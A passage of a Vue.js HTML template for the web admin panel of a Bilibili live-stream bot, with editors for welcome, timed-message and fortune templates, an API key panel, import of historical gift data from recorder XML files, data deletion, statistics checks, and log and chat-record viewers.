                            <button @click="honorWelcomeTplEntries.push({text: '', time_start: 0, time_end: 23})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加模板</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="showHonorWelcomeTplModal = false" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveHonorWelcomeTplModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── 大航海欢迎多模板编辑弹窗 ── -->
                <div v-if="showGuardWelcomeTplModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">🛳️ 大航海欢迎多模板</h3>
                            <button @click="showGuardWelcomeTplModal = false" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-4">
                            <p class="text-xs text-gray-500">每个等级可配置多条模板，支持时段，随机选择。</p>
                            <div v-for="(level, lk) in {'captain':'舰长','commander':'提督','governor':'总督'}" :key="lk" class="border rounded p-3 bg-gray-100">
                                <h4 class="text-xs font-bold mb-2">{{ level }} <span class="text-gray-400">({{ lk }})</span></h4>
                                <div v-for="(t, ti) in (guardWelcomeTplEntries[lk]||[])" :key="ti" class="border-t border-gray-200 pt-2 mt-2 space-y-1">
                                    <div class="flex items-center justify-between">
                                        <span class="text-[10px] text-gray-400">#{{ ti+1 }}</span>
                                        <button @click="guardWelcomeTplEntries[lk].splice(ti, 1)" class="text-red-400 text-[10px] underline">删除</button>
                                    </div>
                                    <label class="text-xs text-gray-500">内容
                                        <input type="text" v-model="t.text" class="border p-1 rounded w-full text-sm mt-1" :placeholder="'欢迎'+level+'{uname}~'">
                                    </label>
                                    <label class="flex items-center gap-1 text-[10px] text-gray-500 mt-1">
                                        <input type="checkbox" v-model="t.allDay" class="w-3 h-3" @change="t.time_start=0; t.time_end=23">
                                        全天生效
                                    </label>
                                    <div v-if="!t.allDay" class="grid grid-cols-2 gap-2">
                                        <label class="text-xs text-gray-500">起始
                                            <input type="number" v-model.number="t.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm">
                                        </label>
                                        <label class="text-xs text-gray-500">结束
                                            <input type="number" v-model.number="t.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm">
                                        </label>
                                    </div>
                                </div>
                                <button @click="addGuardTpl(lk)" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-[11px] font-medium mt-1">➕ 添加{{ level }}模板</button>
                            </div>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="showGuardWelcomeTplModal = false" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveGuardWelcomeTplModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── 定时消息多模板编辑弹窗 ── -->
                <div v-if="showPeriodicTplModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">⏰ 定时消息多模板</h3>
                            <button @click="showPeriodicTplModal = false" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <p class="text-xs text-gray-500">每条消息可设置生效时段，机器人每次随机选一条当前时段生效的发送。</p>
                            <div v-for="(t, ti) in periodicTplEntries" :key="ti" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">消息 #{{ ti+1 }}</span>
                                    <button @click="periodicTplEntries.splice(ti, 1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <label class="text-xs text-gray-500">内容
                                    <input type="text" v-model="t.text" class="border p-1 rounded w-full text-sm mt-1" placeholder="点个关注不迷路喵~">
                                </label>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1">
                                    <input type="checkbox" v-model="t.allDay" class="w-3.5 h-3.5" @change="t.time_start=0; t.time_end=23">
                                    全天生效
                                </label>
                                <div v-if="!t.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始小时
                                        <input type="number" v-model.number="t.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                    <label class="text-xs text-gray-500">结束小时
                                        <input type="number" v-model.number="t.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                </div>
                                <p class="text-[10px] text-gray-400">起始≤结束=当天，起始>结束=跨天（如 22~6）</p>
                            </div>
                            <button @click="periodicTplEntries.push({text: '', time_start: 0, time_end: 23})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加消息</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="showPeriodicTplModal = false" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="savePeriodicTplModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── 签文多文本编辑弹窗 ── -->
                <div v-if="showFortuneTplModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">🎴 签文编辑</h3>
                            <button @click="showFortuneTplModal = false" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-4">
                            <p class="text-xs text-gray-500">每个类型可添加多条签文，抽签时随机选一条使用。留空则使用默认签文。</p>
                            <div v-for="(ft, fti) in fortuneTypes" :key="ft.key" class="border rounded p-3 bg-gray-50">
                                <h4 class="text-xs font-bold mb-1">{{ ft.label }}</h4>
                                <div v-for="(txt, txi) in (fortuneTplEntries[ft.key]||[])" :key="txi" class="flex items-center gap-2 mb-1">
                                    <input type="text" v-model="fortuneTplEntries[ft.key][txi]" class="border p-1 rounded w-full text-sm" :placeholder="ft.placeholder">
                                    <button @click="fortuneTplEntries[ft.key].splice(txi, 1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium shrink-0">删</button>
                                </div>
                                <button @click="addFortuneText(ft.key)" class="text-blue-500 text-[10px] underline mt-1">➕ 添加{{ ft.label }}签文</button>
                            </div>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="showFortuneTplModal = false" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveFortuneTplModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <hr>
                <h3 class="text-sm font-bold">🎴 自定义签文</h3>
                <p class="text-xs text-gray-500">修改 #抽签 命令的签文内容。每个类型可填多条，随机选。留空用默认。</p>
                <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                    <span class="text-xs text-gray-500">📋 全部签文共 {{ fortuneTotalEntries }} 条</span>
                    <button @click="openFortuneTplModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                </div>

                <div class="flex items-center gap-4 mt-4 flex-wrap">
                    <button @click="saveRoomConfig" class="bg-blue-500 hover:bg-blue-600 text-white px-6 py-2 rounded text-sm">保存</button>
                    <button @click="exportRoomConfig()" class="bg-green-500 hover:bg-green-600 text-white px-4 py-2 rounded text-sm">📤 导出配置</button>
                    <button @click="importRoomConfig()" class="bg-orange-500 hover:bg-orange-600 text-white px-4 py-2 rounded text-sm">📥 导入配置</button>
                    <select v-model="applyBotTemplate" class="border p-1 rounded text-xs">
                        <option value="">套用模板...</option>
                        <option v-for="t in botTemplates" :key="t.name" :value="t.name">{{ t.name }}</option>
                    </select>
                    <button v-if="applyBotTemplate" @click="applyTemplateToBot" class="bg-purple-500 hover:bg-purple-600 text-white px-2.5 py-1 rounded text-xs">应用</button>
                    <span v-if="roomSaveMsg" class="text-sm" :class="roomSaveOk ? 'text-green-600' : 'text-red-500'">{{ roomSaveMsg }}</span>
                    <span v-if="roomSaveOk" class="text-xs text-yellow-600">💡 保存后对正在运行的机器人自动生效（端口 / 数据库路径 / 房间号变更需重启）</span>
                    <span v-if="applyTemplateMsg" class="text-xs" :class="applyTemplateOk ? 'text-green-600' : 'text-red-500'">{{ applyTemplateMsg }}</span>
                </div>
                <div class="flex items-center gap-3 mt-2 flex-wrap">
                    <button v-if="selectedRoom" @click="restartSingleBot(selectedRoom.room_id)" class="bg-yellow-500 hover:bg-yellow-600 text-white px-3 py-2 rounded text-sm text-xs">🔄 重启此机器人</button>
                    <!-- 详情页以前**没有**停止按钮：用户想停只能回房间列表找，
                         找不到就会去点「重启」再等它自己停，然后来报「点停止没用」。 -->
                    <button v-if="selectedRoom" @click="stopRoom(selectedRoom.room_id)" class="bg-red-500 hover:bg-red-600 text-white px-3 py-2 rounded text-sm text-xs">⏹ 停止此机器人</button>
                    <button @click="editRoomConfig(selectedRoom?.room_id)" class="bg-gray-200 hover:bg-gray-300 text-gray-700 px-3 py-2 rounded text-sm text-xs">🔄 刷新</button>
                </div>
            </div>
        </div>

        <!-- 数据管理 -->
        <div v-if="roomSubTab==='manage'" class="max-w-full sm:max-w-lg mx-auto space-y-4">
            <!-- API 外部接口配置 -->
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm" :class="{'opacity-60': !roomApiEnabled}">
                <div class="flex items-center justify-between mb-3">
                    <h2 class="text-lg font-bold">🔌 API 外部接口</h2>
                    <!-- 开关 -->
                    <label class="relative inline-flex items-center cursor-pointer">
                        <input type="checkbox" class="sr-only peer" :checked="roomApiEnabled" @change="toggleRoomApi">
                        <div class="w-11 h-6 bg-gray-200 peer-focus:outline-none peer-focus:ring-2 peer-focus:ring-blue-300 rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                        <span class="ms-3 text-sm font-medium" :class="roomApiEnabled ? 'text-green-600' : 'text-gray-400'">{{ roomApiEnabled ? '已开启' : '已关闭' }}</span>
                    </label>
                </div>
                <p class="text-xs text-gray-500 mb-3">
                    供 AstrBot 插件等第三方服务按房间查询礼物/盲盒数据。
                    <a href="https://github.com/yujianke100/Ayabot-astrbot-plugin" target="_blank" class="text-blue-500 hover:underline">查看插件</a>
                </p>

                <template v-if="roomApiEnabled">
                    <!-- 开启了但密钥为空：服务端现在**一律拒绝**空 token，
                         所以这个状态下「已开启」是骗人的 —— 外部查询其实全 401。
                         以前这种配置还会退化成「人人可读」（空 == 空）。 -->
                    <div v-if="!roomApiFullKey"
                         class="bg-red-50 border border-red-200 rounded-lg p-2 mb-2 text-xs text-red-700">
                        ⚠️ <strong>没有密钥，外部查询实际不可用</strong>（服务端拒绝空密钥的请求）。
                        点下面的「重新生成密钥」即可。
                    </div>
                    <!-- API 地址 -->
                    <label class="text-xs text-gray-500 mt-3 block">API 地址
                        <div class="flex items-center mt-1">
                            <input type="text" :value="roomApiUrl" readonly class="border p-2 rounded-l w-full text-sm bg-gray-50 font-mono text-xs" @click="copyText(roomApiUrl, 'apiMsg')">
                            <button @click="copyText(roomApiUrl, 'apiMsg')" class="bg-gray-200 hover:bg-gray-300 px-3 py-2 rounded-r text-sm border-l-0" title="复制">📋</button>
                        </div>
                        <span class="text-xs text-gray-400">将以上地址和下方密钥填入插件配置</span>
                    </label>

                    <!-- 密钥 -->
                    <label class="text-xs text-gray-500 mt-3 block">API 密钥
                        <div class="flex items-center mt-1">
                            <input type="text" :value="roomApiFullKey" readonly class="border p-2 rounded-l w-full text-sm bg-gray-50 font-mono text-xs select-all">
                            <button @click="copyText(roomApiFullKey, 'apiMsg')" class="bg-gray-200 hover:bg-gray-300 px-3 py-2 rounded-r text-sm border-l-0" title="复制">📋</button>
                        </div>
                        <span class="text-xs text-gray-400">点击 📋 复制密钥</span>
                    </label>

                    <!-- 操作按钮 -->
                    <div class="flex items-center gap-2 mt-3">
                        <button @click="regenerateRoomApiKey" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm" :disabled="roomApiBusy">
                            {{ roomApiBusy ? '处理中...' : '🔄 重新生成密钥' }}
                        </button>
                    </div>
                </template>

                <template v-else>
                    <div class="py-6 text-center text-gray-400 text-sm">API 接口已关闭，开启后即可查看地址和密钥</div>
                </template>

                <div v-if="apiMsg" class="mt-2 text-sm" :class="apiMsgOk ? 'text-green-600' : 'text-red-500'">{{ apiMsg }}</div>
            </div>

            <!-- 历史数据导入（录播弹幕 XML） -->
            <div id="xmlImportPanel" class="bg-white p-4 sm:p-6 rounded-xl shadow-sm">
                <h2 class="text-lg font-bold mb-1">📥 导入历史数据</h2>
                <p class="text-xs text-gray-500 mb-1">
                    用录播工具（如录播姬 BililiveRecorder）保存的弹幕 <b>.xml</b> 补历史送礼排行与上舰记录。
                    机器人只能记录运行期间的礼物，这里可以把以前的场次补进来。
                </p>
                <p class="text-xs text-amber-600 mb-3">
                    建议先点「预检」看清楚会导入什么，确认后再导入。同一份文件重复导入不会重复计数，导入后也可以整批撤销。
                </p>
                <div class="flex flex-col sm:flex-row sm:items-center gap-2 flex-wrap">
                    <input type="file" accept=".xml,text/xml,application/xml" multiple ref="xmlFileInput"
                           @change="onXmlFilesPicked"
                           class="text-xs border rounded p-1.5 w-full sm:w-auto sm:max-w-xs file:mr-2 file:py-1 file:px-2 file:rounded file:border-0 file:bg-blue-50 file:text-blue-600">
                    <label class="text-xs text-gray-600 flex items-center gap-1 whitespace-nowrap">
                        <input type="checkbox" v-model="xmlSkipOverlap" class="w-4 h-4">
                        跳过与实时记录重叠的部分
                    </label>
                    <button @click="xmlDryRun" :disabled="xmlBusy || !xmlFiles.length"
                            class="bg-gray-200 hover:bg-gray-300 disabled:opacity-50 text-gray-700 px-3 py-2 rounded text-sm whitespace-nowrap">
                        {{ xmlBusy ? '处理中...' : '🔍 预检' }}
                    </button>
                    <button @click="xmlDoImport" :disabled="xmlBusy || !xmlPreview.length"
                            class="bg-blue-500 hover:bg-blue-600 disabled:bg-blue-300 text-white px-4 py-2 rounded text-sm whitespace-nowrap">
                        导入
                    </button>
                    <span v-if="xmlFiles.length" class="text-xs text-gray-400">已选 {{ xmlFiles.length }} 个文件</span>
                </div>

                <div v-if="xmlError" class="mt-3 text-sm text-red-500">{{ xmlError }}</div>

                <!-- 预检结果 -->
                <div v-if="xmlPreview.length" class="mt-3 space-y-2">
                    <div v-for="(p, i) in xmlPreview" :key="i" class="border rounded p-3 text-xs">
                        <div class="flex items-center justify-between gap-2 flex-wrap">
                            <span class="font-bold text-sm break-all">{{ p.name }}</span>
                            <span v-if="!p.ok" class="text-red-500">❌ {{ p.error }}</span>
                            <span v-else-if="p.stats.overlap_gifts || p.stats.overlap_guards" class="text-amber-600">
                                ⚠️ 与已有实时记录重合 {{ p.stats.overlap_gifts }} 条礼物
                                <template v-if="p.stats.overlap_guards">、{{ p.stats.overlap_guards }} 条上舰</template>
                            </span>
                            <span v-else class="text-green-600">✅ 可以导入</span>
                        </div>
                        <div v-if="p.ok" class="mt-2 grid grid-cols-2 sm:grid-cols-3 gap-x-4 gap-y-1 text-gray-600">
                            <span>时间段：{{ fmtRange(p.stats) }}</span>
                            <span>礼物：{{ p.stats.gifts }} 条 / {{ p.stats.gift_num }} 件</span>
                            <span>上舰：{{ p.stats.guards }} 条</span>
                            <span>盲盒：{{ p.stats.blindbox }} 条</span>
                            <span>礼物金额：约 {{ p.stats.value_yuan }} 元</span>
                            <span>上舰金额：约 {{ p.stats.guard_value_yuan }} 元</span>
                            <span v-if="p.stats.would_insert !== undefined">
                                将新增：{{ p.stats.would_insert }} 条礼物
                                <template v-if="p.stats.would_insert_guards">、{{ p.stats.would_insert_guards }} 条上舰</template>
                            </span>
                            <span v-if="p.stats.dropped_no_uid">无 UID 丢弃：{{ p.stats.dropped_no_uid }} 条</span>
                            <span v-if="p.stats.unknown_price_events" class="text-amber-600">
                                未识别价格的礼物：{{ p.stats.unknown_price_events }} 条
                            </span>
                        </div>
                        <div v-if="p.ok && p.stats.unknown_price_names && p.stats.unknown_price_names.length"
                             class="mt-1 text-[11px] text-amber-600 break-all">
                            这些礼物查不到价格，数量照常记、金额记 0：{{ p.stats.unknown_price_names.join('、') }}
                        </div>
                        <div v-for="(w, wi) in (p.ok ? (p.stats.warnings || []) : [])" :key="wi"
                             class="mt-1 text-[11px] text-amber-600">💡 {{ w }}</div>
                    </div>
                </div>

                <div v-if="xmlMsg" class="mt-3 text-sm" :class="xmlMsgOk ? 'text-green-600' : 'text-red-500'">{{ xmlMsg }}</div>

                <!-- 已导入批次 -->
                <div class="mt-4 pt-3 border-t">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold text-gray-600">已导入的记录</span>
                        <button @click="loadXmlImports" class="text-xs text-blue-500 hover:underline">刷新</button>
                    </div>
                    <div v-if="!xmlImports.length" class="text-xs text-gray-400 py-2">还没有导入过历史数据</div>
                    <div v-for="imp in xmlImports" :key="imp.source"
                         class="flex items-center justify-between gap-2 py-1.5 border-b last:border-0 text-xs">
                        <div class="min-w-0">
                            <div class="font-medium truncate">{{ imp.name }}</div>
                            <div class="text-gray-400">
                                {{ imp.gift_events }} 条礼物<template v-if="imp.guard_events">、{{ imp.guard_events }} 条上舰</template>
                                · {{ fmtDay(imp.first_ts) }}<template v-if="fmtDay(imp.last_ts) !== fmtDay(imp.first_ts)"> ~ {{ fmtDay(imp.last_ts) }}</template>
                            </div>
                        </div>
                        <button @click="xmlUndoImport(imp)" class="bg-red-50 hover:bg-red-100 text-red-600 px-2.5 py-1 rounded whitespace-nowrap">撤销</button>
                    </div>
                </div>
            </div>

            <!-- 数据删除 -->
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm">
                <h2 class="text-lg font-bold mb-4 text-red-600">⚠️ 数据管理</h2>
                <p class="text-sm text-gray-500 mb-4">注意：删除操作不可恢复。礼物数据保留天数在「机器人配置 → 数据保留」中设置。</p>
                <div class="flex items-end gap-2">
                    <label class="text-xs text-gray-500 flex-1">日期<input type="date" v-model="delDate" class="border p-2 rounded w-full text-sm mt-1"></label>
                    <button @click="confirmDelete('gift')" class="bg-red-500 hover:bg-red-600 text-white px-3 py-2 rounded text-sm h-[38px]">删除送礼</button>
                    <button @click="confirmDelete('danmaku')" class="bg-red-500 hover:bg-red-600 text-white px-3 py-2 rounded text-sm h-[38px]">删除弹幕</button>
                </div>
                <div v-if="delResult" class="mt-4 text-sm">{{ delResult }}</div>
            </div>

            <!-- 统计自检 / 修复 -->
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm mt-4" id="statsCheckPanel">
                <h2 class="text-lg font-bold mb-1">🧮 统计自检</h2>
                <p class="text-sm text-gray-500 mb-4">
                    检查「送礼明细」和「月度汇总」是否一致。汇总表是逐条累加出来的，
                    历史上只要有一次没累加（旧版本、异常退出、手工改库），汇总就会一直偏少。
                    点「自检」只看不改；确实对不上再点「重算」。
                    <br>
                    排行榜、导出、弹幕里的「#盲盒统计」现在**一律按明细现算**，所以即使这里显示有偏差，
                    那些地方的数字也是准的 —— 重算只是为了让汇总表也跟上。
                </p>
                <div class="flex items-center gap-2 flex-wrap">
                    <button @click="statsCheck()" :disabled="statsBusy"
                            class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm disabled:opacity-50">自检</button>
                    <button @click="statsRepair()" :disabled="statsBusy || !statsDirty"
                            class="bg-amber-500 hover:bg-amber-600 text-white px-4 py-2 rounded text-sm disabled:opacity-50">按明细重算</button>
                    <span class="text-xs text-gray-400">重算只影响还有明细的月份，已过保留期的历史汇总不会被动到</span>
                </div>
                <div v-if="statsMsg" class="mt-3 text-sm"
                     :class="statsOk ? 'text-green-600' : 'text-red-600'">{{ statsMsg }}</div>
                <div v-if="statsRows.length" class="mt-3 overflow-x-auto">
                    <table class="text-xs w-full">
                        <thead>
                            <tr class="text-gray-500 text-left border-b">
                                <th class="py-1 pr-3">月份</th>
                                <th class="py-1 pr-3">UID</th>
                                <th class="py-1 pr-3">明细（条数/件数/价值）</th>
                                <th class="py-1 pr-3">汇总（条数/件数/价值）</th>
                                <th class="py-1">差额</th>
                            </tr>
                        </thead>
                        <tbody>
                            <tr v-for="row in statsRows" :key="row.month + '-' + row.uid" class="border-b last:border-0">
                                <td class="py-1 pr-3">{{ row.month }}</td>
                                <td class="py-1 pr-3">{{ row.uid }}</td>
                                <td class="py-1 pr-3">{{ row.detail.join(' / ') }}</td>
                                <td class="py-1 pr-3">{{ row.aggregate.join(' / ') }}</td>
                                <td class="py-1" :class="row.delta.some(d => d) ? 'text-red-600' : ''">{{ row.delta.join(' / ') }}</td>
                            </tr>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>

        <!-- Bot 日志 -->
        <div v-if="roomSubTab==='log'" class="max-w-full sm:max-w-4xl mx-auto">
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4">
                <div class="flex flex-col sm:flex-row sm:items-center sm:justify-between gap-2">
                    <h2 class="text-lg font-bold whitespace-nowrap">📋 Bot 日志</h2>
                    <div class="flex items-center gap-2 flex-wrap">
                        <span class="text-xs text-gray-400 w-full sm:w-auto sm:mr-1">日志级别在「机器人配置」中修改，重启后生效</span>
                        <button @click="clearBotLog" class="bg-red-500 hover:bg-red-600 text-white px-3 py-2 rounded text-sm whitespace-nowrap">清空</button>
                        <button @click="downloadUrl('/api/rooms/'+selectedRoom.room_id+'/log/export', 'bot_'+selectedRoom.room_id+'.log')" class="bg-green-500 hover:bg-green-600 text-white px-3 py-2 rounded text-sm whitespace-nowrap">📤 导出</button>
                        <button @click="loadBotLog" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm whitespace-nowrap">刷新</button>
                    </div>
                </div>
                <div ref="logContainer" class="bg-gray-900 text-green-300 p-4 rounded text-xs font-mono max-h-[600px] overflow-y-auto whitespace-pre-wrap" v-html="botLogContent"></div>
                <div v-if="!botLogContent" class="text-gray-400 text-center py-4">暂无日志或日志文件不存在</div>
            </div>
        </div>

        <!-- 弹幕记录 -->
        <div v-if="roomSubTab==='danmaku'" class="max-w-full sm:max-w-4xl mx-auto">
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4">
                <div class="flex items-center justify-between">
                    <h2 class="text-lg font-bold">💬 弹幕记录</h2>
                    <div class="flex items-center gap-2">
                        <button @click="dmExportSelected" class="bg-green-500 hover:bg-green-600 text-white px-3 py-2 rounded text-sm">📤 导出CSV</button>
                        <button @click="clearDanmakuLog" class="bg-red-500 hover:bg-red-600 text-white px-3 py-2 rounded text-sm">清空</button>
                        <button @click="loadDanmakuLog" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">刷新</button>
                    </div>
                </div>

                <!-- 日期选择 + 排序 -->
                <div class="relative flex items-center gap-2 flex-wrap">
                    <button @click="dmShowCal = !dmShowCal" class="border p-2 rounded text-sm bg-white">
                        {{ dmSelectedDates.size ? '已选 '+dmSelectedDates.size+' 天' : '点击选择日期' }}
                        <span v-if="dmDateFrom && dmDateTo && dmDateFrom !== dmDateTo" class="text-gray-400 ml-1">({{ dmDateFrom }} ~ {{ dmDateTo }})</span>
                        <span v-else-if="dmDateFrom" class="text-gray-400 ml-1">({{ dmDateFrom }})</span>
                    </button>
                    <button @click="dmAsc = !dmAsc; loadDanmakuLog()" class="border p-2 rounded text-sm bg-white hover:bg-gray-50" :title="dmAsc ? '旧到新' : '新到旧'">
                        {{ dmAsc ? '📅 旧→新' : '📅 新→旧' }}
                    </button>
                    <span class="text-xs text-gray-400">{{ dmDates.length }} 天有数据，点击日期可多选</span>
                    <div v-if="dmShowCal" @click.stop class="absolute top-full left-0 mt-1 bg-white border rounded-xl shadow-lg z-50 p-3 w-[300px]">
                        <div class="flex justify-between items-center mb-2">
                            <button @click="dmStepMonth(-1)" class="px-2 py-1 hover:bg-gray-100 rounded text-sm">&lt;</button>
                            <span class="text-sm font-bold">{{ dmCalYear }}年{{ dmCalMonth+1 }}月</span>
                            <button @click="dmStepMonth(1)" class="px-2 py-1 hover:bg-gray-100 rounded text-sm">&gt;</button>
                        </div>
                        <div class="grid grid-cols-7 gap-1 text-center text-xs mb-1">
                            <div class="text-gray-400 font-medium">日</div><div class="text-gray-400 font-medium">一</div><div class="text-gray-400 font-medium">二</div><div class="text-gray-400 font-medium">三</div><div class="text-gray-400 font-medium">四</div><div class="text-gray-400 font-medium">五</div><div class="text-gray-400 font-medium">六</div>
                        </div>
                        <div class="grid grid-cols-7 gap-1">
                            <template v-for="(day,i) in dmCalDays" :key="i">
                                <div v-if="!day" class="h-8"></div>
                                <button v-else :disabled="!day.hasData" @click="dmToggleDate(day.ymd)"
                                        class="h-8 rounded text-xs transition"
                                        :class="day.selected ? 'bg-blue-600 text-white font-bold ring-2 ring-blue-300' : (day.hasData ? 'bg-blue-100 text-blue-700 hover:bg-blue-200 cursor-pointer' : 'text-gray-300 cursor-not-allowed')">
                                    {{ day.d }}
                                </button>
                            </template>
                        </div>
                        <div class="flex justify-between mt-3 pt-2 border-t border-gray-100">
                            <button @click="dmSelectedDates = new Set(); dmShowCal = false" class="text-xs text-gray-500 hover:text-gray-700">取消</button>
                            <span class="text-[10px] text-gray-400 leading-5">蓝色=有数据，点击多选</span>
                            <button @click="dmShowCal = false; loadDanmakuLog()" class="text-xs bg-blue-500 text-white px-3 py-1 rounded hover:bg-blue-600">✅ 确认</button>
                        </div>
                    </div>
                </div>

                <div v-if="danmakuErr" class="text-red-500 text-sm">{{ danmakuErr }}</div>

                <!-- 弹幕表格 -->
                <div v-if="danmakuRows.length" class="overflow-x-auto">
                    <table class="w-full text-sm">
                        <thead><tr class="bg-gray-50 sticky top-0"><th class="p-2 text-left">时间</th><th class="p-2 text-left">用户</th><th class="p-2 text-left">UID</th><th class="p-2 text-left">内容</th></tr></thead>
                        <tbody>
                            <tr v-for="r in danmakuRows" :key="r.id" class="border-t hover:bg-gray-50">
                                <td class="p-2 whitespace-nowrap text-xs text-gray-500">{{ fmtDanmakuTime(r.ts) }}</td>
                                <td class="p-2 font-medium">{{ r.uname }}</td>
                                <td class="p-2 text-xs text-gray-400">{{ r.uid }}</td>
                                <td class="p-2 max-w-xs truncate">{{ r.content }}</td>
                            </tr>
                        </tbody>
                    </table>
                    <div class="flex items-center justify-between mt-4 text-sm">
                        <div class="text-gray-500">共 {{ danmakuTotal }} 条</div>
                        <div class="flex gap-2 items-center">
                            <button @click="danmakuOffset = Math.max(0, danmakuOffset - danmakuLimit)"
                                    :disabled="danmakuOffset === 0"
                                    class="px-3 py-1 rounded border text-sm"
                                    :class="danmakuOffset === 0 ? 'text-gray-300 cursor-not-allowed' : 'hover:bg-gray-100'">上一页</button>
                            <span class="text-gray-500">第 {{ danmakuPage }} 页</span>
                            <button @click="danmakuOffset += danmakuLimit"
                                    :disabled="danmakuOffset + danmakuLimit >= danmakuTotal"
                                    class="px-3 py-1 rounded border text-sm"
                                    :class="danmakuOffset + danmakuLimit >= danmakuTotal ? 'text-gray-300 cursor-not-allowed' : 'hover:bg-gray-100'">下一页</button>
                        </div>
                    </div>
                </div>
                <div v-else-if="!danmakuErr" class="text-gray-400 text-center py-8">暂无弹幕记录</div>
            </div>
        </div>
    </div>
</div>

<!-- ══════ B站账号管理（已合并到 用户管理） ══════ -->

<!-- ══════ 全局配置 ══════ -->
<div v-if="tab==='global'" class="max-w-3xl mx-auto">
    <div class="bg-white p-6 rounded-xl shadow-sm space-y-4">
        <h2 class="text-lg font-bold">⚙️ 全局配置</h2>
        <div class="text-sm space-y-2">
            <div class="flex items-center gap-2">
                <span class="text-gray-500">Web 端口:</span>
                <span class="font-mono font-bold">{{ cfgPort }}</span>
            </div>
            <div class="flex items-center gap-2">
                <span class="text-gray-500">监听地址:</span>
                <span class="font-mono">{{ cfgHost }}</span>
            </div>
        </div>
        <div class="bg-yellow-50 border border-yellow-200 rounded p-3 text-xs text-yellow-700">
            💡 端口和监听地址通过 <code class="bg-yellow-100 px-1 rounded">config.yaml</code> 或环境变量
            <code class="bg-yellow-100 px-1 rounded">AYABOT_PORT</code> 配置，修改后需重启服务生效。
        </div>
    </div>

    <!-- ══════ 预设模板 ══════ -->
    <div class="bg-white p-6 rounded-xl shadow-sm space-y-4 mt-4">
        <div class="flex items-center justify-between">
            <h2 class="text-lg font-bold">📋 预设模板</h2>
            <div class="flex gap-2">
                <button @click="showAddTemplate = 'llm'" class="bg-blue-500 hover:bg-blue-600 text-white px-3 py-1.5 rounded text-xs">➕ AI模板</button>
                <button @click="showAddTemplate = 'bot'" class="bg-green-500 hover:bg-green-600 text-white px-3 py-1.5 rounded text-xs">➕ 机器人模板</button>
            </div>
        </div>
